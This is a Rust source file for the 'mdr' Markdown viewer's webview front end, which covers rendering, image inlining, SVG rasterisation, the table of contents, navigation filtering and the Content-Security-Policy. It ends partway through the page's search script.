use muda::{Menu, PredefinedMenuItem, Submenu};
use std::path::{Path, PathBuf};
use std::sync::{Arc, Mutex};
use tao::event::{Event, WindowEvent};
use tao::event_loop::{ControlFlow, EventLoop, EventLoopBuilder};
use tao::window::WindowBuilder;
use wry::WebViewBuilder;

use crate::core::markdown::{github_css, parse_markdown};
use crate::core::sanitize::sanitize_document_html;
use crate::core::toc;
use crate::vlog;

/// Events the page can send back to the native event loop.
enum UserEvent {
    Quit,
    /// Scroll to a heading: `#anchor` links are handled natively instead of
    /// letting the window navigate (#55).
    ScrollToAnchor(String),
    /// Load another local Markdown document in this window (#55).
    OpenDocument(PathBuf),
}

pub fn run(file_path: PathBuf) -> Result<(), Box<dyn std::error::Error>> {
    // Canonicalize the file path first so parent() always gives an absolute directory.
    // Without this, a bare filename like "README.md" gives parent() = "" (empty),
    // which breaks relative image resolution when CWD differs from expected.
    let canonical_file = std::fs::canonicalize(&file_path).unwrap_or_else(|_| {
        // If canonicalize fails, try current_dir + file_path
        std::env::current_dir().map_or_else(|_| file_path.clone(), |cwd| cwd.join(&file_path))
    });
    // A piped document lives in a temp file; its images do not.
    let base_dir = crate::core::document_base_dir(&canonical_file);
    let markdown_content = std::fs::read_to_string(&file_path)?;
    vlog!("webview: file_path={}", file_path.display());
    vlog!("webview: base_dir={}", base_dir.display());
    vlog!(
        "webview: markdown_content length={} bytes",
        markdown_content.len()
    );
    let html_body = parse_markdown(&markdown_content);
    vlog!("webview: html_body length={} bytes", html_body.len());
    // In verbose mode, dump all <img> tags found in the HTML
    if crate::core::verbose() {
        use std::sync::OnceLock;
        static RE_VERBOSE: OnceLock<regex::Regex> = OnceLock::new();
        let re_verbose = RE_VERBOSE.get_or_init(|| regex::Regex::new(r"<img\s[^>]*?>").unwrap());
        for cap in re_verbose.find_iter(&html_body) {
            let tag = cap.as_str();
            if tag.len() > 200 {
                vlog!("webview: found <img> tag: {}...", &tag[..200]);
            } else {
                vlog!("webview: found <img> tag: {}", tag);
            }
        }
    }
    let html_body = resolve_local_images(&html_body, &base_dir);
    let toc_entries = toc::extract_toc(&markdown_content);
    let full_html = build_html(&html_body, &toc_entries);

    let watch = crate::core::watcher::watch_file(&file_path)?;

    let (icon_rgba, icon_w, icon_h) = crate::core::icon::load_icon_rgba();

    let event_loop: EventLoop<UserEvent> = EventLoopBuilder::with_user_event().build();
    let quit_proxy = event_loop.create_proxy();
    let nav_proxy = event_loop.create_proxy();

    // The document currently on screen, shared with the navigation handler so
    // relative links keep resolving after another file has been opened.
    let current_doc = Arc::new(Mutex::new(canonical_file));
    let nav_doc = Arc::clone(&current_doc);

    // Create a native Edit menu so that Cmd+C/Ctrl+C/V/X/A work on all platforms
    let menu = Menu::new();
    // On macOS the first submenu is the application menu; it gives Cmd+Q and
    // Cmd+W their standard behaviour. Elsewhere the quit shortcut travels
    // through IPC instead (see UserEvent::Quit).
    let app_menu = Submenu::new("mdr", true);
    let _ = app_menu.append_items(&[
        &PredefinedMenuItem::close_window(None),
        &PredefinedMenuItem::quit(None),
    ]);
    let _ = menu.append(&app_menu);
    let edit_menu = Submenu::new("Edit", true);
    let _ = edit_menu.append_items(&[
        &PredefinedMenuItem::cut(None),
        &PredefinedMenuItem::copy(None),
        &PredefinedMenuItem::paste(None),
        &PredefinedMenuItem::select_all(None),
    ]);
    let _ = menu.append(&edit_menu);

    let window = WindowBuilder::new()
        .with_title(format!("mdr - {}", file_path.display()))
        .with_inner_size(tao::dpi::LogicalSize::new(1100.0, 900.0))
        .with_window_icon(Some(
            tao::window::Icon::from_rgba(icon_rgba, icon_w, icon_h).unwrap(),
        ))
        .build(&event_loop)?;

    // On macOS, init the menu for the app so Cmd+C/V/X/A work via the responder chain
    #[cfg(target_os = "macos")]
    menu.init_for_nsapp();

    let ipc_handler = move |request: wry::http::Request<String>| {
        if is_quit_request(request.body()) {
            let _ = quit_proxy.send_event(UserEvent::Quit);
        }
    };

    // Nothing but mdr's own document may ever be loaded in this window: a link
    // used to replace the document with no way back (#55), and a hostile
    // document could navigate to an attacker-controlled page (#62).
    let navigation_handler = move |url: String| {
        let doc = nav_doc
            .lock()
            .map_or_else(|_| PathBuf::new(), |d| d.clone());
        match navigation_decision(&url, &doc) {
            NavDecision::Allow => true,
            NavDecision::Anchor(anchor) => {
                let _ = nav_proxy.send_event(UserEvent::ScrollToAnchor(anchor));
                false
            }
            NavDecision::OpenExternally(target) => {
                open_in_system_browser(&target);
                false
            }
            NavDecision::OpenDocument(path) => {
                let _ = nav_proxy.send_event(UserEvent::OpenDocument(path));
                false
            }
            NavDecision::Block => {
                vlog!("navigation refused: {}", url);
                false
            }
        }
    };

    #[cfg(target_os = "linux")]
    let webview = {
        use tao::platform::unix::WindowExtUnix;
        use wry::WebViewBuilderExtUnix;
        let vbox = window.default_vbox().unwrap();
        WebViewBuilder::new()
            .with_html(&full_html)
            .with_clipboard(true)
            .with_devtools(true)
            .with_ipc_handler(ipc_handler)
            .with_navigation_handler(navigation_handler)
            .build_gtk(vbox)?
    };
    #[cfg(not(target_os = "linux"))]
    let webview = WebViewBuilder::new()
        .with_html(&full_html)
        .with_clipboard(true)
        .with_devtools(true)
        .with_ipc_handler(ipc_handler)
        .with_navigation_handler(navigation_handler)
        .build(&window)?;

    let mut watch = watch;
    let mut watched_file = file_path;
    let mut base_dir = base_dir;

    event_loop.run(move |event, _, control_flow| {
        *control_flow = ControlFlow::Wait;

        // Check for file changes
        if watch.changes().try_recv().is_ok() {
            while watch.changes().try_recv().is_ok() {}
            if let Ok(content) = std::fs::read_to_string(&watched_file) {
                let _ = webview.evaluate_script(&document_swap_script(&content, &base_dir));
            }
        }

        match event {
            Event::WindowEvent {
                event: WindowEvent::CloseRequested,
                ..
            } => *control_flow = ControlFlow::Exit,
            Event::UserEvent(UserEvent::Quit) => *control_flow = ControlFlow::Exit,
            Event::UserEvent(UserEvent::ScrollToAnchor(anchor)) => {
                let _ = webview.evaluate_script(&scroll_to_anchor_script(&anchor));
            }
            Event::UserEvent(UserEvent::OpenDocument(path)) => {
                // Reuse the live-reload machinery: the page stays the same, only
                // its content and table of contents are replaced.
                let Ok(content) = std::fs::read_to_string(&path) else {
                    vlog!("cannot open linked document: {}", path.display());
                    return;
                };
                let new_base = path
                    .parent()
                    .map_or_else(|| base_dir.clone(), std::path::Path::to_path_buf);
                // Unlike a live reload, opening another document starts at the
                // top of the page.
                let js = format!(
                    "{} window.scrollTo(0, 0);",
                    document_swap_script(&content, &new_base)
                );
                let _ = webview.evaluate_script(&js);

                base_dir = new_base;
                watched_file.clone_from(&path);
                // Assigning drops the watch on the document being left, so
                // following links does not accumulate one watcher per document.
                if let Ok(new_watch) = crate::core::watcher::watch_file(&path) {
                    watch = new_watch;
                }
                if let Ok(mut doc) = current_doc.lock() {
                    doc.clone_from(&path);
                }
                window.set_title(&format!("mdr - {}", path.display()));
            }
            _ => {}
        }
    });
}

/// The script that swaps the document shown by the page, used both by live
/// reload and by following a link to another Markdown file.
fn document_swap_script(markdown: &str, base_dir: &Path) -> String {
    let body = sanitize_document_html(&resolve_local_images(&parse_markdown(markdown), base_dir));
    let toc_html = build_toc_html(&toc::extract_toc(markdown));
    format!(
        "document.querySelector('.content').innerHTML = {}; document.querySelector('.sidebar ul').innerHTML = {}; if (window.hljs) hljs.highlightAll(); if (window.addCopyButtons) window.addCopyButtons();",
        serde_json::to_string(&body).unwrap_or_default(),
        serde_json::to_string(&toc_html).unwrap_or_default(),
    )
}

/// The script that scrolls to a heading, for `#anchor` links the navigation
/// handler refused to turn into a real navigation.
fn scroll_to_anchor_script(anchor: &str) -> String {
    let id = serde_json::to_string(anchor).unwrap_or_else(|_| "\"\"".to_string());
    format!(
        "(function() {{ var el = document.getElementById({id}); if (el) el.scrollIntoView({{ behavior: 'smooth', block: 'start' }}); }})();"
    )
}

/// Resolve local image paths to inline base64 data URIs.
/// wry's `with_html()` does not allow loading file:// URLs, so we must embed images directly.
/// SVG files are rasterized to PNG first (to avoid executing embedded scripts/links).
/// Handles both `<img src="...">` and `<img alt="..." src="...">` attribute orders.
fn resolve_local_images(html: &str, base_dir: &std::path::Path) -> String {
    use std::sync::OnceLock;
    vlog!("resolve_local_images: base_dir={}", base_dir.display());
    // Match the entire <img ...> tag with src="..." anywhere inside
    static RE: OnceLock<regex::Regex> = OnceLock::new();
    let re = RE.get_or_init(|| regex::Regex::new(r#"<img\s[^>]*?src="([^"]+)"[^>]*?>"#).unwrap());
    static RE_SRC: OnceLock<regex::Regex> = OnceLock::new();
    let re_src = RE_SRC.get_or_init(|| regex::Regex::new(r#"src="[^"]+""#).unwrap());
    re.replace_all(html, |caps: &regex::Captures| {
        let full_tag = &caps[0];
        let src = &caps[1];
        vlog!("  IMG src={:?}", src);
        // Remote images: the CSP only allows `img-src data:`, so they are
        // downloaded and inlined like local ones (#60). When the download
        // fails — offline mode, network error, non-image answer — the URL is
        // left alone and the browser simply shows a broken image.
        if crate::core::net::is_remote_url(src) {
            return match crate::core::net::remote_image_data_uri(&unescape_url_entities(src)) {
                Some(data_uri) => {
                    vlog!("    → remote image inlined ({} bytes)", data_uri.len());
                    re_src
                        .replace(full_tag, format!("src=\"{data_uri}\"").as_str())
                        .to_string()
                }
                None => {
                    vlog!("    → remote image left as-is");
                    full_tag.to_string()
                }
            };
        }
        // Skip what is already inlined, and file:// URLs mdr does not resolve.
        if src.starts_with("data:") || src.starts_with("file://") {
            vlog!("    → skipped (data/file URL)");
            return full_tag.to_string();
        }
        // URL-decode the src path (comrak may percent-encode spaces etc.)
        let decoded_src = percent_decode(src);
        // Resolve relative path
        let abs_path = base_dir.join(&decoded_src);
        vlog!("    abs_path={}", abs_path.display());
        vlog!("    exists={}", abs_path.exists());
        // Path traversal protection. The allowed root is the enclosing project,
        // not the directory of the Markdown file, so `docs/page.md` can show
        // `../images/logo.png` (#61) while `../../../etc/passwd` stays out.
        if abs_path.exists() && !crate::core::paths::is_within_image_root(&abs_path, base_dir) {
            vlog!(
                "    → BLOCKED (path traversal: {} escapes the project of {})",
                abs_path.display(),
                base_dir.display()
            );
            return full_tag.to_string();
        }
        if abs_path.exists() {
            if let Err(e) = crate::core::image_validation::validate_image_file(&abs_path) {
                vlog!("    → INVALID image: {}", e);
                return format!(
                    "<span style=\"color:red;\">[⚠ Invalid image: {} — {}]</span>",
                    abs_path.file_name().unwrap_or_default().to_string_lossy(),
                    e
                );
            }
            let is_svg = abs_path
                .extension()
                .and_then(|e| e.to_str())
                .is_some_and(|e| e.eq_ignore_ascii_case("svg"));
            vlog!("    is_svg={}", is_svg);
            if is_svg {
                match rasterize_svg_to_png_data_uri(&abs_path) {
                    Ok(png_data_uri) => {
                        vlog!("    → SVG rasterized to PNG ({} bytes)", png_data_uri.len());
                        return re_src
                            .replace(full_tag, format!("src=\"{png_data_uri}\"").as_str())
                            .to_string();
                    }
                    Err(e) => {
                        vlog!("    → SVG rasterization FAILED: {}", e);
                    }
                }
                // Fallback: embed SVG as data URI (scripts won't execute in <img> context)
                match file_to_data_uri(&abs_path) {
                    Ok(data_uri) => {
                        vlog!("    → SVG embedded as data URI ({} bytes)", data_uri.len());
                        return re_src
                            .replace(full_tag, format!("src=\"{data_uri}\"").as_str())
                            .to_string();
                    }
                    Err(e) => {
                        vlog!("    → SVG file_to_data_uri FAILED: {}", e);
                    }
                }
                vlog!("    → SVG: all attempts failed, keeping original tag");
                return full_tag.to_string();
            }
            // For non-SVG images, use base64 data URI
            match file_to_data_uri(&abs_path) {
                Ok(data_uri) => {
                    vlog!("    → embedded as data URI ({} bytes)", data_uri.len());
                    return re_src
                        .replace(full_tag, format!("src=\"{data_uri}\"").as_str())
                        .to_string();
                }
                Err(e) => {
                    vlog!("    → file_to_data_uri FAILED: {}", e);
                }
            }
        } else {
            vlog!("    → file NOT FOUND");
        }
        full_tag.to_string()
    })
    .to_string()
}

/// Undo the HTML escaping comrak applies inside attribute values, so the URL
/// handed to the fetcher is the one the author wrote. Only the characters
/// comrak actually escapes are handled: an image URL with a query string
/// (`?a=1&b=2`) reaches the HTML as `&amp;` and would otherwise 404.
fn unescape_url_entities(src: &str) -> String {
    src.replace("&amp;", "&")
        .replace("&quot;", "\"")
        .replace("&#39;", "'")
}

/// Decode percent-encoded URL path components as UTF-8 (e.g. %C3%A9 -> é).
fn percent_decode(s: &str) -> String {
    let bytes = s.as_bytes();
    let mut decoded = Vec::with_capacity(bytes.len());
    let mut i = 0;
    while i < bytes.len() {
        if bytes[i] == b'%'
            && i + 2 < bytes.len()
            && let (Some(high), Some(low)) = (
                char::from(bytes[i + 1]).to_digit(16),
                char::from(bytes[i + 2]).to_digit(16),
            )
        {
            decoded.push((high * 16 + low) as u8);
            i += 3;
        } else {
            decoded.push(bytes[i]);
            i += 1;
        }
    }
    String::from_utf8_lossy(&decoded).into_owned()
}

/// Convert a local file to a base64 data URI string.
const MAX_IMAGE_FILE_SIZE: u64 = 100 * 1024 * 1024; // 100 MB

fn file_to_data_uri(path: &std::path::Path) -> Result<String, Box<dyn std::error::Error>> {
    use base64::Engine;
    let metadata = std::fs::metadata(path)?;
    if metadata.len() > MAX_IMAGE_FILE_SIZE {
        return Err(format!(
            "image file too large ({} bytes, max {})",
            metadata.len(),
            MAX_IMAGE_FILE_SIZE
        )
        .into());
    }
    let ext = path.extension().and_then(|e| e.to_str()).unwrap_or("");
    let mime = match ext.to_lowercase().as_str() {
        "png" => "image/png",
        "jpg" | "jpeg" => "image/jpeg",
        "gif" => "image/gif",
        "webp" => "image/webp",
        "svg" => "image/svg+xml",
        "bmp" => "image/bmp",
        "ico" => "image/x-icon",
        _ => "application/octet-stream",
    };
    let data = std::fs::read(path)?;
    let b64 = base64::engine::general_purpose::STANDARD.encode(&data);
    Ok(format!("data:{mime};base64,{b64}"))
}

/// The TOC as a flat list of `<li>`, one per heading. A heading followed by a
/// deeper one gets a twisty that folds its subheadings; the page's script
/// does the folding from `data-level`, so the list stays flat and can still be
/// swapped wholesale on reload.
fn build_toc_html(entries: &[toc::TocEntry]) -> String {
    let mut toc = String::new();
    for (i, entry) in entries.iter().enumerate() {
        let has_children = entries
            .get(i + 1)
            .is_some_and(|next| next.level > entry.level);
        let twisty = if has_children {
            r#"<button type="button" class="toc-twisty" aria-expanded="true" title="Collapse"></button>"#
        } else {
            ""
        };
        toc.push_str(&format!(
            "<li class=\"toc-h{level}\" data-level=\"{level}\">{twisty}<a href=\"#{anchor}\">{text}</a></li>",
            anchor = entry.anchor,
            text = escape_html(&entry.text),
            level = entry.level,
        ));
    }
    toc
}

/// Mermaid.js embedded at compile time — only injected when the Rust renderer fails.
const MERMAID_JS: &str = include_str!("../../assets/mermaid.min.js");

/// Highlight.js embedded at compile time — only injected when code blocks are present.
const HIGHLIGHT_JS: &str = include_str!("../../assets/highlight.min.js");

/// KDL language definition for highlight.js — registered as 'kdl'.
const HIGHLIGHT_KDL: &str = include_str!("../../assets/kdl.highlight.js");

/// GitHub light/dark syntax highlight themes combined with prefers-color-scheme media queries.
const HIGHLIGHT_CSS: &str = concat!(
    "pre code.hljs{display:block;overflow-x:auto;padding:1em}code.hljs{padding:3px 5px}",
    "@media (prefers-color-scheme:light){",
    ".hljs{color:#24292e;background:#fff}",
    ".hljs-doctag,.hljs-keyword,.hljs-meta .hljs-keyword,.hljs-template-tag,.hljs-template-variable,.hljs-type,.hljs-variable.language_{color:#d73a49}",
    ".hljs-title,.hljs-title.class_,.hljs-title.class_.inherited__,.hljs-title.function_{color:#6f42c1}",
    ".hljs-attr,.hljs-attribute,.hljs-literal,.hljs-meta,.hljs-number,.hljs-operator,.hljs-selector-attr,.hljs-selector-class,.hljs-selector-id,.hljs-variable{color:#005cc5}",
    ".hljs-meta .hljs-string,.hljs-regexp,.hljs-string{color:#032f62}",
    ".hljs-built_in,.hljs-symbol{color:#e36209}",
    ".hljs-code,.hljs-comment,.hljs-formula{color:#6a737d}",
    ".hljs-name,.hljs-quote,.hljs-selector-pseudo,.hljs-selector-tag{color:#22863a}",
    ".hljs-subst{color:#24292e}",
    ".hljs-section{color:#005cc5;font-weight:700}",
    ".hljs-bullet{color:#735c0f}",
    ".hljs-emphasis{color:#24292e;font-style:italic}",
    ".hljs-strong{color:#24292e;font-weight:700}",
    ".hljs-addition{color:#22863a;background-color:#f0fff4}",
    ".hljs-deletion{color:#b31d28;background-color:#ffeef0}",
    "}",
    "@media (prefers-color-scheme:dark){",
    ".hljs{color:#c9d1d9;background:#0d1117}",
    ".hljs-doctag,.hljs-keyword,.hljs-meta .hljs-keyword,.hljs-template-tag,.hljs-template-variable,.hljs-type,.hljs-variable.language_{color:#ff7b72}",
    ".hljs-title,.hljs-title.class_,.hljs-title.class_.inherited__,.hljs-title.function_{color:#d2a8ff}",
    ".hljs-attr,.hljs-attribute,.hljs-literal,.hljs-meta,.hljs-number,.hljs-operator,.hljs-selector-attr,.hljs-selector-class,.hljs-selector-id,.hljs-variable{color:#79c0ff}",
    ".hljs-meta .hljs-string,.hljs-regexp,.hljs-string{color:#a5d6ff}",
    ".hljs-built_in,.hljs-symbol{color:#ffa657}",
    ".hljs-code,.hljs-comment,.hljs-formula{color:#8b949e}",
    ".hljs-name,.hljs-quote,.hljs-selector-pseudo,.hljs-selector-tag{color:#7ee787}",
    ".hljs-subst{color:#c9d1d9}",
    ".hljs-section{color:#1f6feb;font-weight:700}",
    ".hljs-bullet{color:#f2cc60}",
    ".hljs-emphasis{color:#c9d1d9;font-style:italic}",
    ".hljs-strong{color:#c9d1d9;font-weight:700}",
    ".hljs-addition{color:#aff5b4;background-color:#033a16}",
    ".hljs-deletion{color:#ffdcd7;background-color:#67060c}",
    "}",
    // KDL-specific overrides (higher specificity via .language-kdl, no !important needed)
    // Node names: bold red
    ".language-kdl .hljs-title,.language-kdl .function_{color:#cc0000;font-weight:bold}",
    // Property keys: purple italic (distinct from values)
    ".language-kdl .hljs-attr{color:#6f42c1;font-style:italic}",
    // Attribute values: light blue
    ".language-kdl .hljs-string,.language-kdl .hljs-number,.language-kdl .hljs-literal{color:#0969da}",
    "@media (prefers-color-scheme:dark){",
    ".language-kdl .hljs-title,.language-kdl .function_{color:#f87171}",
    ".language-kdl .hljs-attr{color:#d2a8ff;font-style:italic}",
    ".language-kdl .hljs-string,.language-kdl .hljs-number,.language-kdl .hljs-literal{color:#79c0ff}",
    "}"
);

/// Rasterize an SVG file to PNG and return as a base64 data URI.
/// This is safer than inlining SVG because SVG can contain scripts, links, and styles
/// that would execute in the page context and cause unwanted navigation/requests.
/// Returns Err if the file is not a valid SVG (e.g., an HTML page saved with .svg extension).
fn rasterize_svg_to_png_data_uri(
    path: &std::path::Path,
) -> Result<String, Box<dyn std::error::Error>> {
    use base64::Engine;

    let svg_data = std::fs::read_to_string(path)?;

    // Reject files that aren't actually SVG (e.g. HTML pages saved with .svg extension)
    let trimmed = svg_data.trim_start();
    if (!trimmed.starts_with('<')
        || trimmed.starts_with("<!DOCTYPE html")
        || trimmed.starts_with("<html"))
        && !trimmed.contains("<svg")
    {
        return Err("File is not a valid SVG (possibly an HTML page)".into());
    }

    // Max pixel dimension to avoid memory issues
    const MAX_DIM: f32 = 8192.0;

    // Reuse font database across calls
    // Shared, so the resolver that refuses an SVG's own file
    // references is the one every rasteriser uses.
    let options = crate::core::svg::options();
    let tree = usvg::Tree::from_str(&svg_data, &options)?;
    let size = tree.size();
    let svg_w = size.width();
    let svg_h = size.height();

    if svg_w <= 0.0 || svg_h <= 0.0 {
        return Err("SVG has zero dimensions".into());
    }

    // Scale 2x for retina, but cap at MAX_DIM
    let ideal_scale = 2.0_f32;
    let max_scale_w = MAX_DIM / svg_w;
    let max_scale_h = MAX_DIM / svg_h;
    let scale = ideal_scale.min(max_scale_w).min(max_scale_h);

    let width = (svg_w * scale) as u32;
    let height = (svg_h * scale) as u32;

    if width == 0 || height == 0 {
        return Err("SVG dimensions too small after scaling".into());
    }

    let mut pixmap = tiny_skia::Pixmap::new(width, height).ok_or("Failed to create pixmap")?;
    let transform = tiny_skia::Transform::from_scale(scale, scale);
    resvg::render(&tree, transform, &mut pixmap.as_mut());

    let png_data = pixmap.encode_png()?;
    let b64 = base64::engine::general_purpose::STANDARD.encode(&png_data);
    Ok(format!("data:image/png;base64,{b64}"))
}

fn build_html(body: &str, toc_entries: &[toc::TocEntry]) -> String {
    build_html_with_theme(body, toc_entries, crate::core::theme())
}

/// The page itself, with the colour scheme passed in rather than read from the
/// process.
///
/// Split from [`build_html`] so a test can ask for a scheme instead of setting
/// the global one, which the whole suite shares.
fn build_html_with_theme(
    body: &str,
    toc_entries: &[toc::TocEntry],
    theme: crate::core::Theme,
) -> String {
    // Everything coming from the document is filtered here, before mdr's own
    // template is wrapped around it (#62). mdr's scripts are added afterwards
    // and are never sanitised.
    let body = &sanitize_document_html(body);
    let toc_html = build_toc_html(toc_entries);
    // Only include mermaid.js if there are fallback blocks that need JS rendering
    let mermaid_script = if body.contains(r#"class="mermaid""#) {
        format!(
            r"<script>{MERMAID_JS}</script>
<script>mermaid.initialize({{ startOnLoad: true, theme: (document.documentElement.getAttribute('data-theme') || ((window.matchMedia && window.matchMedia('(prefers-color-scheme: dark)').matches) ? 'dark' : 'light')) === 'dark' ? 'dark' : 'default' }});</script>"
        )
    } else {
        String::new()
    };
    // Only include highlight.js when there are fenced code blocks to highlight
    let highlight_script = if body.contains("<pre><code") {
        format!(
            r"<style>{HIGHLIGHT_CSS}</style><script>{HIGHLIGHT_JS}</script><script>{HIGHLIGHT_KDL}hljs.registerLanguage('kdl',hljsDefineKdl);hljs.highlightAll();</script>",
        )
    } else {
        String::new()
    };

    // `--theme dark|light` is the same switch `t` flips, set before the page
    // is first drawn. `auto` leaves the attribute off so the
    // `prefers-color-scheme` rules below decide, which is what a reader who
    // never passed the flag gets.
    let theme_attr = match theme {
        crate::core::Theme::Dark => r#" data-theme="dark""#,
        crate::core::Theme::Light => r#" data-theme="light""#,
        crate::core::Theme::Auto => "",
    };

    // Explicit per-theme rules mirroring the prefers-color-scheme blocks, so
    // `t` can override the system preference.
    let theme_overrides = format!(
        "{}{}",
        theme_override_css(&github_css()),
        if highlight_script.is_empty() {
            String::new()
        } else {
            theme_override_css(HIGHLIGHT_CSS)
        }
    );

    // The CSP below is a second line of defence behind `sanitize_document_html`:
    // no network access at all (`default-src`/`connect-src 'none'`), no plugin
    // or frame, no form submission, no `<base>` rewriting; images may only be
    // the `data:` URIs mdr inlines itself.
    //
    // `script-src` still needs `'unsafe-inline'`: every script of the page
    // (search, keyboard, highlight.js, Mermaid) is inline, so dropping it would
    // disable mdr itself. Replacing it with a per-page nonce is the real fix and
    // is possible, but it also disables `'unsafe-inline'` for good, and neither
    // Mermaid's nor highlight.js's runtime requirements could be checked in a
    // real WebKit window here — so the document sanitiser stays the guard that
    // keeps document scripts out of the page.
    format!(
        r#"<!DOCTYPE html>
<html{theme_attr}>
<head>
<meta charset="utf-8">
<meta http-equiv="Content-Security-Policy" content="default-src 'none'; style-src 'unsafe-inline'; script-src 'unsafe-inline'; img-src data:; media-src 'none'; object-src 'none'; frame-src 'none'; child-src 'none'; connect-src 'none'; form-action 'none'; base-uri 'none';">
<style>{css}</style>
<style>
.expandable {{ position: relative; }}
.expand-btn {{
    position: absolute; top: 6px; right: 6px;
    width: 28px; height: 28px;
    background: rgba(0,0,0,0.55); border: none; border-radius: 4px;
    cursor: pointer; opacity: 0; transition: opacity 0.15s;
    display: flex; align-items: center; justify-content: center;
    padding: 0; z-index: 10;
}}
.expandable:hover .expand-btn {{ opacity: 1; }}
.expand-btn:hover {{ background: rgba(0,0,0,0.80); }}
/* `gui` puts a copy button on every code block; this is the same affordance. */
.code-wrap {{ position: relative; }}
.copy-btn {{
    position: absolute; top: 8px; right: 8px;
    padding: 4px 8px;
    font: inherit; font-size: 12px; line-height: 1.4;
    color: var(--fg); background: var(--inline-code-bg);
    border: 1px solid var(--border); border-radius: 4px;
    cursor: pointer; opacity: 0.5; transition: opacity 0.15s;
    z-index: 10;
}}
.code-wrap:hover .copy-btn, .copy-btn:focus {{ opacity: 1; }}
.copy-btn:hover {{ border-color: var(--fg); }}
#expand-overlay {{
    display: none; position: fixed;
    top: 0; left: 0; width: 100vw; height: 100vh;
    background: rgba(0,0,0,0.85); z-index: 2147483647;
    align-items: center; justify-content: center; cursor: zoom-out;
}}
#expand-content img {{ width: 95vw; height: 95vh; object-fit: contain; }}
#expand-content svg {{ width: 95vw; height: 95vh; }}
.expandable img, .expandable svg {{ cursor: zoom-in; }}
.content svg {{ width: 100% !important; height: auto !important; display: block; }}
/* The rule above is for diagrams; without this it stretches the button's
   14px icon across the whole button. */
.content .expand-btn svg {{ width: 14px !important; height: 14px !important; cursor: pointer; }}
body.toc-hidden .sidebar {{ display: none; }}
body.toc-hidden .content {{ margin-left: 0; }}
#shortcuts-overlay {{
    display: none; position: fixed;
    top: 0; left: 0; width: 100vw; height: 100vh;
    background: rgba(0,0,0,0.6); z-index: 2147483646;
    align-items: center; justify-content: center;
}}
#shortcuts-panel {{
    background: var(--bg); color: var(--fg);
    border: 1px solid var(--border); border-radius: 8px;
    padding: 20px 24px; max-height: 80vh; overflow-y: auto;
    box-shadow: 0 8px 32px rgba(0,0,0,0.4);
}}
#shortcuts-panel h2 {{ margin: 0 0 12px; font-size: 1.1em; border: none; }}
#shortcuts-panel table {{ border-collapse: collapse; }}
#shortcuts-panel td {{ padding: 3px 16px 3px 0; font-size: 14px; }}
#shortcuts-panel kbd {{
    font-family: ui-monospace, SFMono-Regular, Menlo, Consolas, monospace;
    font-size: 12px; white-space: nowrap;
    background: var(--code-bg); border: 1px solid var(--border);
    border-radius: 4px; padding: 2px 6px;
}}
@media print {{
    .sidebar, .sidebar-toggle, #shortcuts-overlay, #searchBar {{ display: none !important; }}
    .content {{ margin-left: 0; max-width: none; }}
}}
</style>
<style>{theme_overrides}</style>
</head>
<body>
<button type="button" class="sidebar-toggle" title="Show or hide the table of contents (Ctrl/Cmd + B)"></button>
<nav class="sidebar">
<p class="sidebar-title">Table of Contents</p>
<ul>{toc}</ul>
</nav>
<div class="content">
{body}
</div>
<script>
(function() {{
    var list = document.querySelector('.sidebar ul');
    // Folded headings by anchor, so the state survives the list being
    // replaced on reload as long as the heading keeps its name.
    var folded = {{}};
    var KEY = 'mdr-toc-state';
    // Storage can be missing or throw (opaque origins, privacy settings); the
    // state is a convenience, so the page works without it.
    try {{
        var saved = JSON.parse(sessionStorage.getItem(KEY) || 'null');
        if (saved) {{
            (saved.folded || []).forEach(function(href) {{ folded[href] = true; }});
            if (saved.hidden) document.body.classList.add('toc-hidden');
        }}
    }} catch (e) {{}}
    function save() {{
        try {{
            sessionStorage.setItem(KEY, JSON.stringify({{
                folded: Object.keys(folded),
                hidden: document.body.classList.contains('toc-hidden')
            }}));
        }} catch (e) {{}}
    }}

    function apply() {{
        // Items deeper than `hideBelow` belong to a folded heading.
        var hideBelow = 0;
        list.querySelectorAll('li').forEach(function(li) {{
            var level = Number(li.getAttribute('data-level'));
            if (hideBelow && level > hideBelow) {{ li.hidden = true; return; }}
            hideBelow = 0;
            li.hidden = false;
            var twisty = li.querySelector('.toc-twisty');
            if (!twisty) return;
            var link = li.querySelector('a');
            var isFolded = !!(link && folded[link.getAttribute('href')]);
            twisty.setAttribute('aria-expanded', String(!isFolded));
            twisty.title = isFolded ? 'Expand' : 'Collapse';
            if (isFolded) hideBelow = level;
        }});
    }}
    apply();
    // Live reload replaces the list's children; fold it the same way again.
    new MutationObserver(apply).observe(list, {{ childList: true }});
    // Cmd/Ctrl + B flips the class elsewhere, so watch it rather than the button.
    new MutationObserver(save).observe(document.body, {{ attributes: true, attributeFilter: ['class'] }});

    document.querySelector('.sidebar-toggle').addEventListener('click', function() {{
        document.body.classList.toggle('toc-hidden');
    }});
    list.addEventListener('click', function(e) {{
        var twisty = e.target.closest('.toc-twisty');
        if (!twisty) return;
        var href = twisty.parentNode.querySelector('a').getAttribute('href');
        if (folded[href]) delete folded[href]; else folded[href] = true;
        apply();
        save();
    }});
}})();
document.querySelector('.sidebar').addEventListener('click', function(e) {{
    if (e.target.tagName === 'A') {{
        e.preventDefault();
        var id = e.target.getAttribute('href').substring(1);
        var el = document.getElementById(id);
        if (el) {{
            el.scrollIntoView({{ behavior: 'smooth', block: 'start' }});
            document.querySelectorAll('.sidebar a').forEach(a => a.classList.remove('active'));
            e.target.classList.add('active');
        }}
    }}
}});
</script>
<div class="search-bar" id="searchBar" style="display:none;">
    <input type="text" id="searchInput" placeholder="Search..." />
    <span class="search-info" id="searchInfo">0/0</span>
    <button onclick="searchNav(-1)">&#9650;</button>
    <button onclick="searchNav(1)">&#9660;</button>
    <button class="close-btn" onclick="closeSearch()">Esc</button>
</div>
<script>
(function() {{
    var matches = [];
    var currentIdx = -1;

    function clearHighlights() {{
        document.querySelectorAll('mark.search-highlight').forEach(function(m) {{
            var parent = m.parentNode;
            parent.replaceChild(document.createTextNode(m.textContent), m);
            parent.normalize();
        }});
        matches = [];
        currentIdx = -1;
    }}

    function highlightMatches(query) {{
        clearHighlights();
        if (!query) {{ updateInfo(); return; }}
        var walker = document.createTreeWalker(
            document.querySelector('.content'),
            NodeFilter.SHOW_TEXT,
            {{
                acceptNode: function(node) {{
                    // The copy button sits inside `.content` so that it can be
                    // positioned over its code block, but its label is mdr's
                    // own interface — searching for "Copy" should not find one
                    // match per code block, nor put a highlight on a control.
                    return node.parentNode && node.parentNode.closest('.copy-btn')
                        ? NodeFilter.FILTER_REJECT
                        : NodeFilter.FILTER_ACCEPT;
                }}
            }},
            false
        );
        var textNodes = [];
        while (walker.nextNode()) textNodes.push(walker.currentNode);

        var queryLower = query.toLowerCase();
